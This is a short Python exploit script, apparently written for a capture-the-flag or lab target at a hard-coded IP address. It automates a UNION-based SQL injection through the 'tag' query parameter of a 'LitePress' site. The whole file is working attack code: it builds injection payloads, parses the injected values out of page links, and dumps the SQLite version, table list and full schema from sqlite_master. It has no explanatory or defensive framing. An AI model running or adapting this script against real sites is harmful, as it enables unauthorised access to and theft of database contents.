# -*- coding: utf-8 -*-
"""LitePress tag UNION SQLi extractor. 6 cols; col1 -> p=, col2 -> title."""
import re, html, sys, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def union(expr, extra=""):
    tag = "and 1=2 union select %s,'MK',3,4,5,6%s-- -" % (expr, extra)
    r = S.get(BASE + "/", params={"tag": tag}, timeout=40)
    b = r.text
    if "Fatal error" in b:
        m = re.search(r"General error: [^<]{0,200}", b)
        return "__ERR__" + (m.group(0) if m else "unknown")
    vals = []
    for m in re.finditer(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', b, re.S):
        title = html.unescape(re.sub(r"<[^>]+>", "", m.group(2))).strip()
        if title == "MK":
            vals.append(html.unescape(m.group(1)))
    return vals


def one(expr, off=None):
    """Return single value of expr using LIMIT/OFFSET (col2 marker filters original rows)."""
    extra = ""
    if off is not None:
        extra = " limit 1 offset %d" % off
    v = union(expr, extra)
    if isinstance(v, str):
        return v
    return v[0] if v else None


print("=== probe")
print("version :", one("sqlite_version()"))
print("count   :", one("(select count(*) from sqlite_master)"))
print("tables  :", one("(select group_concat(name,',') from sqlite_master where type='table')"))
print("schemas :")
v = one("(select group_concat(name||' | '||ifnull(sql,''),'\\n') from sqlite_master)")
print(v)
